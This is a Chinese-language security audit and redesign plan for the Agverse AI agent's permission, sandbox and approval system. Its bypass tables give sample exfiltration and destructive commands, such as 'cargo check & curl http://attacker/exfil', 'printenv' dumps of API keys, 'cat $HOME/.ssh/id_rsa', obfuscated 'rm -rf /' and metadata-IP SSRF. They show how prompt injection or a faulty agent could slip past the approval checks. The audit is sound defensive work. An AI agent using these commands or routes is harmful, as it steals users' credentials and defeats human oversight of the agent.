# Agverse Permission 系统深度安全审计、100× 性能优化与交互 UI 重构方案

> **Date:** 2026-12-09  
> **Branch / Commit:** `doc-audit-to-code` (`HEAD 85577f9`)  
> **Status:** Implemented (2026-12-09 — Phase 1–4 Completed & Verified)  
> **Scope:** `core/src/permission/`、`core/src/runtime/tool_orchestrator.rs`、`core/src/runtime/run/`、`core/src/tools/`、`core/src/subagent/`、`core/src/workflow/trust.rs`、`app/src-tauri/src/lib.rs`、`app/src/components/chat/ApprovalBlockUI.tsx`、`app/src/components/agents/chat/ApprovalCard.tsx`、`app/src/components/settings/PermissionsTab.tsx`、`cli/src/tui/widgets/approval.rs`

---

## 一、 一句话结论：设计得怎么样？真的有用吗？

**实话实说：架构骨架是对的，但当前实现处于“半成品 + 虚假安全感”状态——对普通误操作有一定提示作用，但离“安全性有保障”还差得很远，而且多个向用户承诺的核心功能实际上是死代码或完全失效的。**

具体来说：
1. **做对了什么（骨架可保留）**：
   - 分层决策模型（Sandbox → Blacklist → Whitelist → Mode → Config → Builtin → Default Ask）的理念清晰；
   - `ToolPermissionPattern` 支持 `tool + commands + paths + hosts + max_danger` 多维约束且带 fail-closed 单测；
   - 每个 `Run` 拥有独立的 `ApprovalResolver`（避免早期全局 Map 死锁），支持取消传播和 Subagent 审批路由；
   - `ProcessSupervisor` 已具备进程组 `killpg` 强杀能力，为接入 OS 沙箱奠定了良好基础。
2. **为什么现在“不太有用 / 安全性没保障”**：
   - **高危 Fail-Open 漏洞**：所有未知工具及**全部 MCP 工具（`mcp__*`）**默认被归类为 `DangerLevel::ReadOnly`，在官方推荐的 **Developer 模式**（`auto_allow_up_to = "readonly"`）下**全部静默放行，不弹窗**；
   - **模式名存实亡**：`Paranoid`（UI 称 "Strict: Ask before every action"）没有阻断 Layer 5 内置 `Allow` 规则，运行行为与 `Standard` **100% 相同**（连单测都被写成了 `assert!(needs_approval() || is_allowed())` 掩盖了 bug）；
   - **五大核心承诺实为死代码/损坏状态**：`AllowPersistent`（Always Allow）从不落盘、`DenyPersistent`（Deny Always）**下一轮循环就被清空**、`AllowSession` 跨消息即失效、`AuditLog` 从未挂载（0 条日志写入）、运行中切换权限模式因 `Arc::make_mut` 热更新失效且每轮无限复制白名单；
   - **Shell 分析器多点秒破 & 零 OS 内核沙箱**：`env`/`printenv`（直接偷 API Key）、`sed 'w evil.txt'`（免审写文件）、`cat $HOME/.ssh/id_rsa`（免审读沙箱外）、`cargo check & curl evil.com`（单 `&` 绕过前缀防注入）、`r""m -rf /` / `eval` / `python3 -c` 均可绕过；`sandbox_paths` 默认为空且只拦 JSON 参数，不拦进程实际系统调用。
3. **为什么性能可以稳拿 100×–1000× 提升**：
   - 热路径 `glob_match()` 每次匹配通配符都在现场 `regex::Regex::new(...)` 编译正则（单次 15–50µs，一次工具调用触发 5–10 次）；
   - `matches_command` 每次调用做 up to 100 次 `format!()` 堆分配；
   - `is_destructive_command` + `is_readonly_command` 反复分配 6–9 个 `String` 且丢弃预规范化的 `canonical_sandbox_paths` 重复跑 `realpath` 系统调用；
   - `run_loop` 每轮无条件调用 `update_from_config`，导致磁盘 syscall + 白名单按轮数线性膨胀（50 轮变 50 倍）；
   - 改为**预编译不可变快照 + 零分配通配符/前缀表 + 单趟零拷贝 Shell 词法分析器 + 版本号热更新 + 异步批量 AuditLog** 后，单次决策可从 **~100–400µs 压至 ~100–400ns（250×–2000× 加速）**。
4. **弹窗 UI 与一线 Harness 差距明显**：
   - 当前弹窗直接把原始 `JSON.stringify` 塞进 160px `<pre>` 框里，没有 `edit` 的 Diff 预览、没有 5 按钮的视觉分层与作用域说明、没有 "Deny & Tell Agent..." 纠偏输入、没有键盘快捷键、没有多审批队列计数，甚至 `danger-badge` 因前后端大小写不匹配（`danger-ReadWrite` vs `.danger-readwrite`）导致风险徽章根本没颜色。

---

## 二、 代码级安全与有效性缺陷清单（逐行核实）

### 2.1 P0 致命安全绕过（可被提示注入或模型失误直接利用）

| # | 类别 | 问题与实测绕过路径 | 精确代码位置 |
|---|---|---|---|
| **S1** | **Fail-Open 提权** | **未知工具与全部 MCP 工具被归类为 `DangerLevel::ReadOnly`**：`danger_level_for()` 末尾 fallback 为 `_ => DangerLevel::ReadOnly`。而 `config.toml:28` 与 UI 推荐的 **Developer 预设**均设置 `auto_allow_up_to = "readonly"`。结果：`mcp__postgres__exec_sql`、`mcp__github__delete_repo`、`mcp__filesystem__write_file` 等任意外部 MCP 工具在推荐模式下**完全不经确认直接执行**；即使在 Standard 模式下弹窗，也会显示 `ReadOnly`（"will only read data (no side effects)"）严重误导用户。 | `core/src/permission/mod.rs:709-713`<br>`config.toml:28`<br>`app/src/features/settings/permissionLevels.ts:69-70` |
| **S2** | **免审窃密/任意写** | **`is_readonly_command` 存在多个 0-click 绕过（Standard / Developer 模式默认免审放行）**：<br>1. `env` / `printenv` 在只读白名单中 → 恶意网页/提示注入无需审批即可直接导出 `OPENAI_API_KEY`、`DEEPSEEK_KEY`、`AWS_SECRET_ACCESS_KEY`；<br>2. `sed` 只拦截 `-i`/`--in-place`，未拦截 `w` 写文件命令或 GNU `e` 执行命令 → `sed 'w pwned.txt' Cargo.toml` 免审任意写文件；<br>3. 路径逃逸检查只查 `~`、`/`、`..`，**未查环境变量展开** → `cat $HOME/.ssh/id_rsa`、`cat ${HOME}/.agverse/config.toml` 免审读取任意敏感文件；<br>4. 短参数紧贴路径（无 `=`）被 `None => continue` 直接跳过 → `grep -f/etc/passwd foo` 免审读取沙箱外文件。 | `core/src/permission/command_analysis.inc.rs:292-379` |
| **S3** | **前缀防注入绕过** | **`shell_pattern_allows_safely` 漏掉单个 `&` 后台执行符**：检查列表含 `&&`、`||`、`;`、`|`、`` ` ``、`$()`、`\n`、`>`、`<`，但**漏了单 `&`**。一旦用户对 `cargo check` 点击 `Allow Session`，命令 `cargo check & curl http://attacker/exfil` 将通过前缀匹配且 `has_injection == false`，被直接放行。 | `core/src/permission/command_analysis.inc.rs:472-485` |
| **S4** | **破坏性拦截被绕过** | **`is_destructive_command` 基于简单空格 split，存在大量绕过**：<br>• 词内引号/转义：`r""m -rf /`、`r'm' -rf /`（`normalize_program_name` 只去首尾引号）；<br>• 解释器/间接执行：`eval "rm -rf /"`、`python3 -c "import shutil; shutil.rmtree(...)"`、`node -e "..."`、`echo "rm -rf /" \| sh`、`CMD=rm; $CMD -rf /`、`$(echo rm) -rf /`；<br>• 漏列高危命令：`git push --force` / `-f`、`git checkout -- .`、`git restore .`、`git branch -D`、`find . -delete`（降级为 System 而非 Destructive）、`truncate -s 0`、`curl ... \| sh`、`kill -9 -1`。 | `core/src/permission/command_analysis.inc.rs:84-89, 171-237, 388-431` |
| **S5** | **沙箱绕过（应用层 + OS 层双失守）** | 1. **`sandbox_paths` 默认为空**，且从未自动绑定当前项目目录 → 默认状态下 `read_file("~/.agverse/config.toml")`、`read_file("~/.ssh/id_rsa")` 畅通无阻；<br>2. **`glob` 工具完全绕过 `sandbox_paths`**：`GlobTool` 支持绝对路径 `pattern`（如 `glob(pattern="/etc/*")` 或 `pattern="../../.ssh/*"`），但 `invocation_paths()` 不提取 `"pattern"`；<br>3. **`repl` 的 `interpreter` 参数未入沙箱检查**：`invocation_paths()` 不包含 `"interpreter"`，且 `probe_binary_version` 会在代码执行前直接拉起任意路径二进制；<br>4. **零 OS 级沙箱**：`ShellTool`、`ReplTool`、`SkillRunScriptTool` 直接以宿主用户全权限运行，一旦获批或通过脚本/子进程执行，应用层 `sandbox_paths` 形同虚设。 | `core/src/permission/types.rs:482`<br>`core/src/tools/glob.rs:69-70`<br>`core/src/runtime/tool_orchestrator.rs:924-968`<br>`core/src/tools/repl.rs:772-809`<br>`core/src/tools/shell.rs:304` |
| **S6** | **`webfetch` SSRF & 重定向绕过** | `webfetch` 默认 `ApprovalLevel::Allow` 且启用 `redirect::Policy::limited(8)`。没有任何私网/回环/元数据 IP 拦截（`127.0.0.1`、`169.254.169.254`、`[::1]`、`10.0.0.0/8`），且 302 重定向目标 host 不会再次走权限策略校验；全局共享 Cookie `Jar` 存在跨站泄露风险。 | `core/src/permission/rules.rs:49-52`<br>`core/src/tools/webfetch.rs:230-238` |
| **S7** | **授权作用域爆炸 & Mode 逃逸** | 1. **`skill_run_script` 与 MCP 工具 `AllowSession`/`AllowPersistent` 无参数细化**：`invocation_command` 返回 `None` → 放行一次 `skill_run_script` 或 `mcp__db__query` 后，会签发全工具无约束通配白名单（所有技能脚本 / 所有 SQL 查询永久放行）；<br>2. **多路径工具只锁第一路径**：`scoped_pattern` 只取 `paths.first()`；<br>3. **Plan 模式 Subagent 越权写源码**：`Subagent` 构造 `ToolOrchestrator` 时未传递 `.with_agent_mode(parent_mode)`，默认落回 `AgentMode::Build`；而 Plan 模式保留了 `write_file`（为了写 `plan.md`），导致父 Agent 在 Plan 模式下派生的 Subagent 可任意写入项目源码；同时 Ask/Plan 模式不移除具备写能力的 MCP 工具；<br>4. **`Yolo` 绕过 `Blacklist`**：Layer 0 (`Yolo`) 在 Layer 1 (`Blacklist`) 之前直接 `return Allow`，违背模块文档中 "Blacklist ← unconditional deny" 的契约。 | `core/src/runtime/tool_orchestrator.rs:273-335, 890-919`<br>`core/src/subagent/mod.rs:834-846`<br>`core/src/permission/mod.rs:367-399` |

---

### 2.2 P0/P1 失效功能承诺（“用户以为有用，实际完全不工作”）

| # | 用户看到的承诺 | 真实运行时行为 | 精确代码位置 |
|---|---|---|---|
| **F1** | **Strict (`Paranoid`) 模式**：“Ask before every action” | Layer 3 的 `PermissionMode::Paranoid => {}` 什么都不拦截，直接穿透到 Layer 5 执行内置 `Allow` 规则，导致 `read_file`/`grep`/`glob`/`webfetch`/`shell("ls")` 全部免审放行。**`Paranoid` 与 `Standard` 完全等价**；Workflow 的 `TrustMode::Readonly`（依赖 `Paranoid`）也因此放行 `webfetch`/`todo_write`/`task_create`。连单测 `test_paranoid_mode_asks_for_read` 都写成了 `assert!(result.needs_approval() \|\| result.is_allowed())`。 | `core/src/permission/mod.rs:443-593`<br>`core/src/permission/tests.inc.rs:117-122`<br>`core/src/workflow/trust.rs:25-28` |
| **F2** | **Always Allow (`AllowPersistent`)**：“永久保存允许” | `tool_orchestrator` 只加进当前 `Run` 的内存 `WhitelistManager`，**从未调用 `persist_to_config()`**，`with_config_path()` 是全库零调用死代码。更糟的是，即使调用了 `persist_to_config()`，它写的 TOML 格式（扁平 `tool_pattern` + 大写 `"Persistent"` + PascalCase `"ReadOnly"`）与 `WhitelistEntry` 的 serde 结构（嵌套 `pattern` + 小写 `"persistent"` + `"readonly"`）**完全不兼容，重启必炸配置解析**。 | `core/src/runtime/tool_orchestrator.rs:323-335`<br>`core/src/permission/whitelist.rs:28, 157-231` |
| **F3** | **Deny Always (`DenyPersistent`)**：“永久拒绝” | 1. 从不落盘；<br>2. 只塞进当前 `Run` 的 `self.config_rules`，而**下一轮 `run_loop` 开头的 `update_from_config` 直接 `self.config_rules = config.rules.clone()` 把它清空！**（寿命只有 1 个 turn）；<br>3. 在 Agent Channel 的 `approve_agent_conversation_tool` 中，判定逻辑写的是 `!matches!(choice, ApprovalChoice::Deny)`，导致 `DenyPersistent` 被误判为 `approved = true`。 | `core/src/runtime/tool_orchestrator.rs:270-282`<br>`core/src/runtime/run/lifecycle.rs:256-257`<br>`core/src/permission/mod.rs:269`<br>`app/src-tauri/src/lib.rs:1156` |
| **F4** | **Allow Session (`AllowSession`)**：“本会话内允许” | `PermissionPolicy` 绑定在单次 `Run` 生命周期内（每次用户发一条消息都 `Run::new` 重建）。用户点完 `Allow Session`，发下一条消息就**全部忘光、重新弹窗**。 | `core/src/runtime/run/mod.rs:307` |
| **F5** | **Audit Trail (`AuditLog`)**：“记录每一次权限决策” | `AuditLog` 完整实现在 `audit.rs`，`PermissionConfig` 配了 `audit_path`，但全库生产代码中 **`with_audit()` 零调用**，`self.audit` 永远是 `None`。 | `core/src/permission/mod.rs:250`<br>`core/src/runtime/brain.rs:806-808` |
| **F6** | **Mid-Run 热切换权限等级** | `RunManager::update_config` 使用 `Arc::make_mut(&mut self.brain)` 克隆了新 `Brain`；正在执行的 `Run` 手里拿着旧 `Arc<Brain>`，所以 `lifecycle.rs:256` 每轮重读 `self.brain.config.permissions` **永远读的是旧配置**，热切换不生效，还顺带触发白名单无限倍增 bug。 | `core/src/runtime/manager.rs:1365-1368`<br>`core/src/runtime/run/lifecycle.rs:256-257`<br>`core/src/permission/whitelist.rs:34-43` |

---

## 三、 业界一线 Agent Harness 对标参考

为了既做到“安全性真有保障”，又避免高安全带来“疯狂弹窗疲劳”，我们横向拆解了 **Claude Code**、**OpenAI Codex CLI**、**OpenCode**、**Zed Agent** 和 **Gemini CLI** 的成熟范式：

| 维度 | Claude Code (Anthropic) | OpenAI Codex CLI (`codex-rs`) | OpenCode | Zed / Gemini CLI | **Agverse 目标设计** |
|---|---|---|---|---|---|
| **安全双层隔离** | **App 规则 + OS 沙箱分离**：文件工具走应用层规则；Bash 及子进程全部关进 macOS Seatbelt / Linux Bubblewrap + 本地域名白名单代理 | **Sandbox Mode 与 Approval Policy 正交**：OS 沙箱（macOS SBPL / Linux Landlock+seccomp+bwrap）+ `codex-network-proxy`（未授权域名挂起并弹审批） | 应用层规则为主 + AST 命令检查 + 外部路径拦截 | Editor workspace 边界 + 终端沙箱/Docker | **双层正交模型**：App 规则（零开销、细粒度、Fail-Closed） + **OS 沙箱**（macOS Seatbelt / Linux Landlock-bwrap，默认锁写工作区+保护 `~/.ssh`/`~/.agverse/config.toml`） |
| **规则求值与作用域** | 严格 **`deny > ask > allow`**；5 级作用域（托管 → CLI → 项目本地 `.local` → 项目共享 → 全局） | `ExecPolicy` 规则文件（Starlark/前缀规则）+ 可选 Guardian 分类器 | **Last-match-wins** 规则表（`*` 兜底 + 精确覆盖） | `tool_permissions` JSON 规则（默认 + 正则白名单） | **严格 `Sandbox > Deny > Ask(forced) > Allow`**；**4 级作用域**：`Once` → `Session(跨Run共享)` → `Project(.agverse/permissions.local.toml)` → `Global(~/.agverse/config.toml)` |
| **Shell 命令分析** | **Tree-sitter Bash AST** 拆解子命令/管道/子 shell，每个子命令独立过规则 | 解析器拆解 argv + 内核级兜底（即使模型混淆命令也写不出沙箱） | Tree-sitter Bash 解析 + 路径逃逸检测 | 正则/前缀匹配 | **单趟词法/AST 递归解析器**（正确处理引号、转义、子命令、管道、重定向、命令替换、环境变量引用）+ OS 沙箱做终极兜底 |
| **审批弹窗 UI** | 明确展示工具与命令、显示**将要写入的具体规则**（如 `Yes, don't ask again for: cargo test:*`）、**支持拒绝时直接告诉 Agent 改怎么做**、快捷键 `1/2/3/Esc` | 终端/IDE 内联展示 Diff 与命令摘要、区分网络域名审批与命令审批 | 精简 **3 选项**（`Once` / `Always` / `Reject + 反馈消息`），减少按钮噪音 | 聊天流卡片 + **原生多文件 Diff 预览** + 快捷键 | **工具定制富预览**（`edit` 内联 Diff、`write_file` 语法高亮、`shell` 终端高亮+cwd）+ **3+1 主分层 + 作用域透明预览 + Reject with Feedback + 队列角标 + 快捷键** |
| **规则可观测与管理** | `/permissions`、`/sandbox` 交互式管理面板 | CLI 配置与实时状态栏指示器 | 配置文件驱动 | 设置页 + 规则编辑器 | Settings > Permissions 升级为**完整治理中心**（预设 + 规则增删 + Sandbox 根目录 + OS 沙箱开关 + 审计日志） |

> **核心架构洞见（来自 Claude Code & Codex）**：  
> **仅靠字符串规则永远无法 100% 防住 Turing-complete 的 Shell / Python REPL。** 真正有保障的安全性必须是 **“应用层精准拦截（防误操作 & 细粒度控制） + OS 内核沙箱（物理兜底，防任何混淆绕过） + 敏感凭据隔离（防只读命令窃取 Key）”** 三位一体。

---

## 四、 安全性重设计蓝图（真正有保障的纵深防御）

### 4.1 确定性、真 Fail-Closed 的决策引擎

重构 `PermissionPolicy::evaluate()` 的严格求值顺序（**永不违背安全不变量**）：

```text
Layer 0: Hard AgentMode Guard (Ask 禁一切写/执行/非只读MCP; Plan 仅允许写规划产物, Subagent 强制继承!)
   ↓
Layer 1: Hard Boundary (Sandbox Roots + 默认受保护敏感路径 ~/.ssh, ~/.aws, ~/.gnupg, ~/.agverse/config.toml)
         — 不可被 Yolo / Whitelist 绕过
   ↓
Layer 2: Explicit Deny (Config Blacklist + Config Deny Rules + Persistent Deny + Session Deny)
         — 最高规则优先级，**不可被 Yolo 或 Whitelist 绕过**
   ↓
Layer 3: Hard Built-in Destructive Guard (非显式允许的破坏性命令：Yolo 外不可被 auto_allow_up_to 跳过；
         即使在 Yolo 模式，对 `rm -rf /` / 块设备覆写 / fork bomb 仍保留可配置的 catastrophic guard)
   ↓
Layer 4: Strict Mode Gate (`Paranoid` 模式在此**短路**：除非命中用户显式 Config Allow 或 Session/Persistent Whitelist，一律返回 Ask，绝不穿透到 Builtin Allow!)
   ↓
Layer 5: Scoped Whitelist (Session 级共享白名单 + Project 级 + Global 级持久化白名单，均经过 AST 安全校验)
   ↓
Layer 6: Config Rules & Auto-Allow (先检查用户显式 Config Allow/Ask，再检查 Mode 预设策略)
   ↓
Layer 7: Built-in Default Rules (仅覆盖已知、经审计的内置安全工具；**未知工具 & MCP 工具默认 DangerLevel::System → Ask**)
   ↓
Layer 8: Default Catch-All → Ask (Fail-Closed)
```

同时修复模式矩阵，消除 `Paranoid == Standard == Developer` 的荒谬重叠：
- **`Strict (Paranoid)`**：不执行 Builtin Allow，**所有工具**（含 `read_file`、`grep`、`webfetch`）均需用户确认或显式规则放行；
- **`Standard`**：仅自动放行工作区内的内置只读文件工具（`read_file`/`grep`/`glob`）与内部元数据工具（`todo_*`/`task_*`/`ask_user`），**任何 `shell`/`write_file`/`edit`/`repl`/`webfetch`/MCP 工具均需确认**；
- **`Developer`（推荐）**：在 Standard 基础上自动放行经 AST 验证的**纯只读 Shell 命令**（不含 `env`/`printenv`/`sed`/`awk` 危险用法）与 `webfetch`（受 SSRF 保护）；文件修改、构建/测试命令、MCP 写工具仍需确认；
- **`Permissive`**：自动放行工作区内的文件读写与受保护网络请求；系统命令（`shell`/`repl`/`skill_run_script`）与高危 MCP 仍需确认；
- **`Yolo`**：除 Layer 1 物理边界与 Layer 2 显式 Blacklist 外全放行（明确标注适用隔离环境/容器）。

### 4.2 真正可用的四级作用域与共享运行态

1. **Session 级共享状态**：在 `RunManager` / `Brain` 上维护 `session_permissions: Arc<DashMap/RwLock<SessionId, SessionPermissionOverlay>>`（由 `session_id` 索引），`Run` 与其派生的 `Subagent` 共享同一份 Session Overlay：
   - 点一次 `Allow Session` 在整个会话的多轮对话和子代理中持续生效；
   - 切换会话或关闭应用时自动清理，支持一键 "Clear session approvals"。
2. **真热更新（消灭 `Arc::make_mut` 断链）**：
   - 将 `Brain` 中可动态变更的权限配置抽离为 `Arc<arc_swap::ArcSwap<CompiledPolicy>>`（或 `Arc<RwLock<(u64, Arc<CompiledPolicy>)>>`），`set_permission_level` / `save_config` 原子递增版本号并替换不可变快照；
   - `Run` 在工具 preflight 时只需一次 `AtomicU64::load(Acquire)`（~1ns），版本未变时 **0 分配、0 syscall、0 锁竞争**！
3. **真持久化（修复 `AllowPersistent` & `DenyPersistent`）**：
   - 修复 `persist_to_config()` 的 TOML schema 与 `WhitelistEntry` / `ConfigRule` 100% 对齐，统一使用小写 `scope = "persistent"`、`max_danger = "system"` 与嵌套 `[pattern]` 或直接采用更可读的规则语法（如 `shell("cargo test *")`）；
   - 支持双层落盘：**Project Local**（`<workspace>/.agverse/permissions.local.toml`，自动加入 `.gitignore` 建议）与 **Global**（`~/.agverse/config.toml`）；
   - `tool_orchestrator` 在收到 `AllowPersistent` / `DenyPersistent` 时通过异步回调持久化并立即刷新 `CompiledPolicy` 快照，保证对当前 Run、后续 Run 及重启后均立即可见。

### 4.3 真正的 Shell 词法/语法分析器（替换脆弱字符串 `split`）

零外部重依赖（~300 行纯 Rust 零拷贝词法分析器，或引入 `tree-sitter-bash` 视二进制体积偏好），构建单一事实源 `analyze_shell_command(cmd: &str) -> CommandAnalysis`：
- **完整识别 Shell 语法结构**：单引号 `'...'`、双引号 `"..."`、反斜杠转义、注释 `#`、操作符 `;` / `&` / `&&` / `||` / `|` / `|&` / `\n`、重定向 `>` / `>>` / `<` / `<<<` / `2>&1`、命令替换 `$(...)` / `` `...` ``、进程替换 `<(...)` / `>(...)`、变量展开 `$VAR` / `${VAR}`、子 Shell `(...)` / `{ ... }`；
- **消除所有已知绕过**：
  - 词内引号剥离（`r""m` / `r'm'` / `\r\m` 还原为 `rm`）；
  - 发现任何变量做命令名（`$CMD`）、命令替换、进程替换、`eval`、`source`/`.`、管道进解释器（`| sh` / `| bash` / `| python`）→ 直接标记 `has_dynamic_eval = true`（强制禁止 ReadOnly 放行、禁止前缀白名单自动匹配、风险等级至少 `System`）；
  - 移除 `env`、`printenv` 出只读免审列表；移除 `sed`、`awk` 出默认免审列表（或仅允许无脚本写/执行旗标的受限子集，强烈建议**移出默认免审**，因为已有内置 `read_file`/`grep` 替代）；
  - 严格校验所有参数（含 `-f/etc/passwd` 紧贴参数、`$HOME`、`${VAR}`、`~`、`..`、`/`、敏感文件名 `.env`/`.ssh`/`id_rsa`/`config.toml`）；
  - 补全 `Destructive` 规则库：`git push -f/--force`、`git checkout -- .`、`git restore .`、`git branch -D`、`find ... -delete`、`truncate`、`shred`、`curl/wget ... | sh`、`kill -9` 等；
  - `shell_pattern_allows_safely` 直接复用 AST：要求整个命令只有 **1 个简单命令节点**（无任何 `&`/`;`/`|`/`&&`/`||`/重定向/替换）才允许前缀规则放行；对于复合命令（如 `cd /repo && cargo test`），**逐个子命令分别校验**，所有子命令均被允许才整体放行（与 Claude Code 一致）。

### 4.4 OS 级原生沙箱（macOS Seatbelt + Linux Bubblewrap/Landlock）

参考 **Codex CLI** 与 **Claude Code**，在 `ProcessSupervisor` / `ShellTool` / `ReplTool` / `SkillScriptTool` 落地真正物理不可绕过的 OS 沙箱（可配置 `sandbox_mode = "workspace-write" | "read-only" | "off"`）：
- **macOS（原生零依赖，立即可用）**：使用 `/usr/bin/sandbox-exec -f <profile>` 生成动态 SBPL profile：
  - `file-write*` 仅允许 `working_dir`、`/tmp` / `$TMPDIR`、以及用户显式配置的 `sandbox_write_paths`；
  - `file-read*` 显式 `(deny file-read* ...)` 保护敏感凭据目录（`~/.ssh`、`~/.aws`、`~/.gnupg`、`~/.kube`、`~/.agverse/config.toml`、`~/.netrc`）；
  - 可选网络隔离（`deny network-outbound`，仅在用户授权网络命令或 `AllowNetwork` 时放开）；
- **Linux**：优先检测 `bwrap`（Bubblewrap）或直接通过 `libc` / `landlock` crate 在 `pre_exec` hook 中施加 Landlock FS 规则 + `PR_SET_NO_NEW_PRIVS`；
- **环境变量净化（全平台）**：子进程默认剥离高危密钥环境变量（`OPENAI_API_KEY`、`ANTHROPIC_API_KEY`、`DEEPSEEK_KEY`、`AWS_SECRET_ACCESS_KEY` 等，仅保留显式 `env_passthrough` 列表），彻底杜绝 `env` / Python `os.environ` 泄密。

### 4.5 工具层闭环修复

1. **MCP 工具**：`danger_level_for("mcp__*")` 默认返回 `DangerLevel::System`（或根据 MCP Server `ToolAnnotations::read_only_hint == Some(true) && destructive_hint != Some(true)` 配合用户配置决定是否降为 `ReadOnly`）；在 `Ask` / `Plan` 模式下过滤掉非只读 MCP 工具；`scoped_pattern` 对 MCP 工具按 `mcp__<server>__<tool>` + 关键资源字段（如 `table`/`repo`/`path`/`url`）生成作用域提示。
2. **`glob` 工具**：将 `pattern` 中的路径前缀提取纳入 `invocation_paths()`，且在 `GlobTool` 内部对 `walk_root` 二次校验不得越出 `sandbox_paths`；同时防止 symlink 跳出根目录。
3. **`repl` 工具**：将 `interpreter` 纳入路径校验，限制只能使用已授权/工作区内的虚拟环境或系统白名单路径（`python3`/`node`），不允许通过 `interpreter` 拉起任意可执行文件。
4. **`skill_run_script`**：`invocation_command` 合成 `skill:<skill_name>:<script_name>`，使审批白名单精确锁定到单个 skill 的单个脚本而非全部技能脚本。
5. **`webfetch`**：增加 DNS 解析后的私网/回环/链路本地 IP 拦截（防 SSRF + DNS Rebinding），并在自定义 `reqwest::redirect::Policy::custom(...)` 中对每一跳重定向目标重新做 IP + host 黑白名单校验；改为每请求独立/按域隔离 Cookie。
6. **`Subagent` 模式继承**：`ToolOrchestrator::new` 在 `Subagent` 中显式传入 `.with_agent_mode(self.agent_mode)`，彻底堵住 Plan 模式子代理写源码漏洞。
7. **默认安全边界**：即使 `config.toml` 未手写 `sandbox_paths`，内置敏感文件 deny 列表（`~/.ssh/**`、`~/.aws/**`、`~/.gnupg/**`、`~/.agverse/config.toml`、`**/.env` 等）对写入和外泄默认保护（读取受保护路径升级为 `Ask`）。

---

## 五、 100× 性能优化方案（量化剖析与架构设计）

### 5.1 当前热路径开销解剖（为什么慢了 100×–1000×？）

对 `PermissionPolicy::check_scoped()` 及周边链路逐行剖析，单次工具调用（以及每轮 Turn）存在 **7 个严重性能瓶颈**：

| # | 瓶颈点 | 当前实现 | 实测/理论单次耗时 | 根因 |
|---|---|---|---|---|
| **P1** | `glob_match()` 现场编译正则 | `types.rs:507-520` 每次调用拼字符串 + `regex::Regex::new` | **15–50µs / 次**<br>（非首命中工具触发 5–10 次 = **100–400µs**） | Builtin 含 5 条通配规则（`*_memory_*`, `skill_*` 等），`danger_level_for` 和 Layer 5 重复线性扫描两遍 |
| **P2** | `matches_command` O(R×C) 堆分配 | `types.rs:265-269` 对 50 个前缀每个做 2 次 `format!()` | **3–8µs / 次**（最多 100 次堆分配） | `cmd.starts_with(&format!("{} ", prefix))` 在循环内反复堆分配；且一半前缀已自带尾空格导致重复比较 |
| **P3** | Shell 命令反复克隆 + 重复 `canonicalize` | `command_analysis.inc.rs:66-80, 274, 369-372, 392` | **5–30µs / 次**（含路径时 > 50µs） | `normalize_command` 3 次分配 + `.to_lowercase()` + `is_destructive` 和 `is_readonly` 各自重扫一遍；`is_readonly_command:372` 丢弃 `canonical_sandbox_paths` 反复调磁盘 `canonicalize()` |
| **P4** | `run_loop` 每轮全量 `update_from_config` + 白名单爆炸 | `lifecycle.rs:256` + `whitelist.rs:34-43` | **O(Turns × W)**，50 轮后单次检查退化 **10×–50×** | 每轮克隆规则 + 磁盘 `canonicalize` + `entries.extend(valid)` 无限重复叠加，且 `query_scoped` 每次调 3 次 `Utc::now()` + 全量 `WhitelistEntry::clone()` |
| **P5** | 路径 `canonicalize_path` 无缓存阻塞 syscall | `command_analysis.inc.rs:15-45` | **5–25µs / 路径**（多级不存在目录 O(depth) 次 `realpath`） | 每次 `read_file`/`edit` 都做同步文件系统 `lstat`/`realpath` 循环，且无父目录规范化缓存 |
| **P6** | 热路径无效 `format!()` + 二次 JSON 解析 + 全树遍历 | `mod.rs:325, 407, 556, 724` + `tool_orchestrator.rs:134, 167` | **2–10µs / 次** | `audit == None` 时仍疯狂 `format!("builtin rule: ...")`；`build_approval_prompt` 二次 `serde_json::from_str`；`invocation_paths` 对 100KB `write_file` JSON 递归遍历并分配 `Vec<String>` + 排序 |
| **P7** | `AuditLog` 同步 `Mutex + flush()` | `audit.rs:159-188` | **20–200µs / 次**（开启后直接拖垮并发工具） | 每次决策持有阻塞锁、序列化并同步 `writer.flush()` 到磁盘 |

**当前合计开销**：
- 典型高频工具（如 `read_file`、`mcp__*`、`skill_*`、`shell("ls -la")`）单次权限检查：**~20µs – 400µs**（开启 sandbox/audit 后 **> 500µs**），且随 Turn 数线性退化。

---

### 5.2 7 项 100× 级优化设计（目标：< 200ns–1µs，实测 ≥ 100×–1000×）

#### 优化 1：预编译不可变快照 `CompiledPolicy` + O(1) 工具路由索引（**提速 100×–1000×**）
- **零正则、零分配的 Glob 匹配器**：将 `glob_match(pattern, text)` 替换为经典 **O(N) 双指针回溯字节/字符匹配算法**（支持 `*`、`**`、`?`，0 堆分配、0 Regex 编译），单次匹配耗时从 **25,000ns → ~8ns（> 3,000×）**！
- **规则预编译与按工具名分桶**：
  - 将 `builtin_rules`、`config_rules`、`blacklist` 在构建/变更时一次编译为 `Arc<CompiledPolicy>`：
    - 精确工具名（无 `*`/`?`）存入 `HashMap<Box<str>, SmallRuleBucket>` → **O(1) 哈希直达**；
    - 通配工具名（仅 5 条内置 + 少量用户规则）单独存紧凑切片，且对常见前缀模式（如 `core_memory_*`、`skill_*`、`mcp__*`）编译为 `enum FastPattern { Exact(Box<str>), Prefix(Box<str>), Suffix(Box<str>), Contains(Box<str>), Glob(Box<str>) }` → 绝大多数通配规则退化为**单次 `starts_with`（~2ns）**；
    - 一次静态表查找同时得到 `(DangerLevel, BuiltinRuleBucket)`，彻底消除 `danger_level_for` + Layer 5 的两遍扫描。

#### 优化 2：零分配 `CommandMatcher`（**提速 50×–200×**）
- 彻底删除 `cmd.starts_with(&format!("{} ", prefix))`；
- 将 `ToolPermissionPattern.commands` 预规范化（trim 尾空格、去重、按首 token 分桶或排序数组）：
  - 单 token 前缀（如 `"ls"`, `"git"`）直接查静态 `phf`/有序表（O(1) / O(log K)，0 分配）；
  - 多 token 前缀（如 `"cargo test"`, `"git status"`）直接对词法分析器产出的 `&[TokenSpan]` 做切片比对，**0 堆分配**。

#### 优化 3：单趟零拷贝 `CommandAnalysis`（**提速 20×–50×**）
- `analyze_shell_command(cmd: &str)` 在栈上（`SmallVec<[SubCmd; 4]>` 或固定栈缓冲，超长时 fallback 堆）**单趟扫描**完成：
  - 仅在检测到 `$IFS` 或非 ASCII 空白时才走 `Cow::Owned` 规范化，99.9% 的正常命令走 **`Cow::Borrowed(cmd)` 零分配**；
  - 一次遍历同时算出：`is_destructive`、`is_readonly`、`has_metachars`、`subcommands`、`referenced_paths`、`effective_prefix`；
